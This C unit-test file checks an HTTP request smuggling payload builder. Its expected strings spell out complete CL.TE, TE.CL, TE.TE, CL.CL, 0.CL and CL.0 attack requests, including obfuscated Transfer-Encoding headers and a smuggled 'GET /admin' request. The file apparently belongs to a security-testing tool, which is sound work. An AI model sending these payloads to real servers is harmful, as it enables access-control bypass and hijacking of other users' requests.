#include <assert.h>
#include <stdio.h>
#include <string.h>

#include "rawhttp_/smuggle.h"

static void dump(const char *label, const char *data, size_t len) 
{
    printf("--- %s ---\n", label);
    for (size_t i = 0; i < len; i++) putchar(data[i] == '\r' ? '.' : data[i]);
    printf("\n---\n");
}

static void check(const char *label, rh_buf *buf, const char *expected) 
{
    dump(label, buf->data, buf->len);
    assert(buf->len == strlen(expected));
    assert(memcmp(buf->data, expected, buf->len) == 0);
}

/* --- rh_smuggle_parse_technique --- */
static void test_parse_technique(void) 
{
    rh_smuggle_technique t;
    assert(rh_smuggle_parse_technique("cl.te", &t) == RH_OK && t == RH_SMUGGLE_CL_TE);
    assert(rh_smuggle_parse_technique("te.cl", &t) == RH_OK && t == RH_SMUGGLE_TE_CL);
    assert(rh_smuggle_parse_technique("cl.cl", &t) == RH_OK && t == RH_SMUGGLE_CL_CL);
    assert(rh_smuggle_parse_technique("te.te", &t) == RH_OK && t == RH_SMUGGLE_TE_TE);
    assert(rh_smuggle_parse_technique("TE.TE", &t) == RH_OK && t == RH_SMUGGLE_TE_TE);
    assert(rh_smuggle_parse_technique("0.cl", &t) == RH_OK && t == RH_SMUGGLE_0_CL);
    assert(rh_smuggle_parse_technique("0.CL", &t) == RH_OK && t == RH_SMUGGLE_0_CL);
    assert(rh_smuggle_parse_technique("cl.0", &t) == RH_OK && t == RH_SMUGGLE_CL_0);
    assert(rh_smuggle_parse_technique("CL.0", &t) == RH_OK && t == RH_SMUGGLE_CL_0);
    assert(rh_smuggle_parse_technique("CL.TE", &t) == RH_OK && t == RH_SMUGGLE_CL_TE);
    assert(rh_smuggle_parse_technique("bogus", &t) == RH_ERR_PARSE);
    printf("test_parse_technique passed\n");
}

/* --- rh_smuggle_parse_obfs --- */
static void test_parse_obfs(void)
{
    rh_te_obfs o;
    assert(rh_smuggle_parse_obfs("dupe", &o) == RH_OK && o == RH_TE_OBFS_DUPE);
    assert(rh_smuggle_parse_obfs("space-colon", &o) == RH_OK && o == RH_TE_OBFS_SPACE_COLON);
    assert(rh_smuggle_parse_obfs("tab", &o) == RH_OK && o == RH_TE_OBFS_TAB_VALUE);
    assert(rh_smuggle_parse_obfs("leading-space", &o) == RH_OK && o == RH_TE_OBFS_LEADING_SPACE);
    assert(rh_smuggle_parse_obfs("vert-tab", &o) == RH_OK && o == RH_TE_OBFS_VERT_TAB);
    assert(rh_smuggle_parse_obfs("bad-value", &o) == RH_OK && o == RH_TE_OBFS_BAD_VALUE);
    assert(rh_smuggle_parse_obfs("nl", &o) == RH_OK && o == RH_TE_OBFS_NL_VALUE);
    assert(rh_smuggle_parse_obfs("cr", &o) == RH_OK && o == RH_TE_OBFS_CR_VALUE);
    assert(rh_smuggle_parse_obfs("nope", &o) == RH_ERR_PARSE);
    printf("test_parse_obfs passed\n");
}

/* --- TE.TE default: clean TE + obfuscated (dupe) TE, TE.CL-shaped body --- */
static void test_te_te_default_dupe(void)
{
    rh_buf out;
    rh_err e = rh_smuggle_build(RH_SMUGGLE_TE_TE, "vulnerable-website.com", "/", "SMUGGLED", -1,
                                 -1, RH_TE_OBFS_DUPE, &out);
    assert(e == RH_OK);

    const char *expected = "POST / HTTP/1.1\r\n"
                           "Host: vulnerable-website.com\r\n"
                           "Content-Length: 3\r\n"
                           "Transfer-Encoding: chunked\r\n"
                           "Transfer-Encoding: x\r\n"
                           "\r\n"
                           "8\r\n"
                           "SMUGGLED\r\n"
                           "0\r\n"
                           "\r\n";
    check("TE.TE (default dupe obfuscation)", &out, expected);
    rh_buf_free(&out);
    printf("test_te_te_default_dupe passed\n");
}

/* --- TE.TE honors the selected obfuscation variant byte-for-byte --- */
static void test_te_te_obfs_variant(void)
{
    rh_buf out;
    rh_err e = rh_smuggle_build(RH_SMUGGLE_TE_TE, "x", "/", "AB", -1, -1,
                                 RH_TE_OBFS_SPACE_COLON, &out);
    assert(e == RH_OK);
    const char *expected = "POST / HTTP/1.1\r\n"
                           "Host: x\r\n"
                           "Content-Length: 3\r\n"
                           "Transfer-Encoding: chunked\r\n"
                           "Transfer-Encoding : chunked\r\n"
                           "\r\n"
                           "2\r\n"
                           "AB\r\n"
                           "0\r\n"
                           "\r\n";
    check("TE.TE (space-colon obfuscation)", &out, expected);
    rh_buf_free(&out);
    printf("test_te_te_obfs_variant passed\n");
}

/* --- byte-exact match against PortSwigger's canonical CL.TE example --- */
static void test_cl_te_matches_portswigger_example(void) 
{
    rh_buf out;
    rh_err e = rh_smuggle_build(RH_SMUGGLE_CL_TE, "vulnerable-website.com", "/", "SMUGGLED", -1,
                                 -1, RH_TE_OBFS_DUPE, &out);
    assert(e == RH_OK);

    const char *expected = "POST / HTTP/1.1\r\n"
                           "Host: vulnerable-website.com\r\n"
                           "Content-Length: 13\r\n"
                           "Transfer-Encoding: chunked\r\n"
                           "\r\n"
                           "0\r\n"
                           "\r\n"
                           "SMUGGLED";
    check("CL.TE (PortSwigger reference)", &out, expected);

    rh_buf_free(&out);
    printf("test_cl_te_matches_portswigger_example passed\n");
}

/* --- byte-exact match against PortSwigger's canonical TE.CL example --- */
static void test_te_cl_matches_portswigger_example(void) 
{
    rh_buf out;
    rh_err e = rh_smuggle_build(RH_SMUGGLE_TE_CL, "vulnerable-website.com", "/", "SMUGGLED", -1,
                                 -1, RH_TE_OBFS_DUPE, &out);
    assert(e == RH_OK);

    const char *expected = "POST / HTTP/1.1\r\n"
                           "Host: vulnerable-website.com\r\n"
                           "Content-Length: 3\r\n"
                           "Transfer-Encoding: chunked\r\n"
                           "\r\n"
                           "8\r\n"
                           "SMUGGLED\r\n"
                           "0\r\n"
                           "\r\n";
    check("TE.CL (PortSwigger reference)", &out, expected);

    rh_buf_free(&out);
    printf("test_te_cl_matches_portswigger_example passed\n");
}

/* --- CL.CL: default (matching) lengths, then a deliberate mismatch --- */
static void test_cl_cl(void)
{
    rh_buf out;
    rh_err e = rh_smuggle_build(RH_SMUGGLE_CL_CL, "example.com", "/", "hello", -1, -1, RH_TE_OBFS_DUPE, &out);
    assert(e == RH_OK);
    const char *expected_default = "POST / HTTP/1.1\r\n"
                                   "Host: example.com\r\n"
                                   "Content-Length: 5\r\n"
                                   "Content-Length: 5\r\n"
                                   "\r\n"
                                   "hello";
    check("CL.CL (default, matching)", &out, expected_default);
    rh_buf_free(&out);

    /* the actual point: independently override each length to create
     * the conflict a real test needs */
    e = rh_smuggle_build(RH_SMUGGLE_CL_CL, "example.com", "/", "helloXXX", 5, 8, RH_TE_OBFS_DUPE, &out);
    assert(e == RH_OK);
    const char *expected_mismatch = "POST / HTTP/1.1\r\n"
                                    "Host: example.com\r\n"
                                    "Content-Length: 5\r\n"
                                    "Content-Length: 8\r\n"
                                    "\r\n"
                                    "helloXXX";
    check("CL.CL (deliberate mismatch: 5 vs 8)", &out, expected_mismatch);
    rh_buf_free(&out);

    printf("test_cl_cl passed\n");
}

/* --- 0.CL: plain POST, one Content-Length, smuggled as the body --- */
static void test_0_cl(void)
{
    rh_buf out;
    rh_err e = rh_smuggle_build(RH_SMUGGLE_0_CL, "vulnerable-website.com", "/", "SMUGGLED", -1, -1,
                                 RH_TE_OBFS_DUPE, &out);
    assert(e == RH_OK);
    const char *expected = "POST / HTTP/1.1\r\n"
                           "Host: vulnerable-website.com\r\n"
                           "Content-Length: 8\r\n"
                           "\r\n"
                           "SMUGGLED";
    check("0.CL (default, CL matches body)", &out, expected);
    rh_buf_free(&out);

    /* cl1 override LARGER than the body: the timing-based 0.CL tell -
     * back-end hangs waiting for bytes the front-end never sends */
    e = rh_smuggle_build(RH_SMUGGLE_0_CL, "x", "/", "AB", 100, -1, RH_TE_OBFS_DUPE, &out);
    assert(e == RH_OK);
    const char *expected_hang = "POST / HTTP/1.1\r\n"
                                "Host: x\r\n"
                                "Content-Length: 100\r\n"
                                "\r\n"
                                "AB";
    check("0.CL (cl1=100, body short on purpose)", &out, expected_hang);
    rh_buf_free(&out);

    printf("test_0_cl passed\n");
}

/* --- CL.0: plain POST, one Content-Length, smuggled (a full request) as the body --- */
static void test_cl_0(void)
{
    rh_buf out;
    rh_err e = rh_smuggle_build(RH_SMUGGLE_CL_0, "vulnerable-website.com", "/",
                                 "GET /admin HTTP/1.1\r\nHost: x\r\n\r\n", -1, -1,
                                 RH_TE_OBFS_DUPE, &out);
    assert(e == RH_OK);
    const char *expected = "POST / HTTP/1.1\r\n"
                           "Host: vulnerable-website.com\r\n"
                           "Content-Length: 32\r\n"
                           "\r\n"
                           "GET /admin HTTP/1.1\r\nHost: x\r\n\r\n";
    check("CL.0 (default, CL matches body)", &out, expected);
    rh_buf_free(&out);

    /* cl1 override is honored verbatim, never corrected */
    e = rh_smuggle_build(RH_SMUGGLE_CL_0, "x", "/", "AB", 1, -1, RH_TE_OBFS_DUPE, &out);
    assert(e == RH_OK);
    const char *expected_short = "POST / HTTP/1.1\r\n"
                                 "Host: x\r\n"
                                 "Content-Length: 1\r\n" /* wrong on purpose - real len is 2 */
                                 "\r\n"
                                 "AB";
    check("CL.0 (cl1=1, body longer on purpose)", &out, expected_short);
    rh_buf_free(&out);

    printf("test_cl_0 passed\n");
}

/* --- overrides let the caller build an intentionally "wrong" payload,
 * e.g. for off-by-one boundary testing - the builder must never
 * "correct" what's asked for --- */
static void test_overrides_never_corrected(void) 
{
    rh_buf out;
    /* CL.TE with a Content-Length one byte SHORT of what's actually
     * there - a classic off-by-one probe */
    rh_err e = rh_smuggle_build(RH_SMUGGLE_CL_TE, "x", "/", "SMUGGLED", 12, -1, RH_TE_OBFS_DUPE, &out);
    assert(e == RH_OK);
    const char *expected = "POST / HTTP/1.1\r\n"
                           "Host: x\r\n"
                           "Content-Length: 12\r\n" /* wrong on purpose - real len is 13 */
                           "Transfer-Encoding: chunked\r\n"
                           "\r\n"
                           "0\r\n"
                           "\r\n"
                           "SMUGGLED";
    check("CL.TE with deliberately wrong Content-Length", &out, expected);
    rh_buf_free(&out);
    printf("test_overrides_never_corrected passed\n");
}

static void test_rejects_empty_smuggled(void) 
{
    rh_buf out;
    rh_err e = rh_smuggle_build(RH_SMUGGLE_CL_TE, "x", "/", "", -1, -1, RH_TE_OBFS_DUPE, &out);
    printf("test_rejects_empty_smuggled: %s\n", rh_strerror(e));
    assert(e == RH_ERR_INVAL);
    printf("test_rejects_empty_smuggled passed\n");
}

signed main(void) 
{
    test_parse_technique();
    test_parse_obfs();
    test_te_te_default_dupe();
    test_te_te_obfs_variant();
    test_cl_te_matches_portswigger_example();
    test_te_cl_matches_portswigger_example();
    test_cl_cl();
    test_0_cl();
    test_cl_0();
    test_overrides_never_corrected();
    test_rejects_empty_smuggled();
    printf("all T3.2 smuggling payload builder checks passed\n");
    return 0;
}
